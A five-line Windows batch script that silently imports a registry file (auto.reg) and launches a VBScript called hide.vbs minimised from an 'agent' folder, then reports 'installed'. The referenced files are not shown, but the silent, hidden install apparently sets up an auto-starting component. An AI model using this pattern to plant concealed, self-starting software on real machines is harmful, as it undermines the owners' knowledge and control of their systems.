@echo off
cd \agent
regedit /s c:\agent\auto.reg
start /min c:\windows\wscript.exe c:\agent\hide.vbs
echo installed
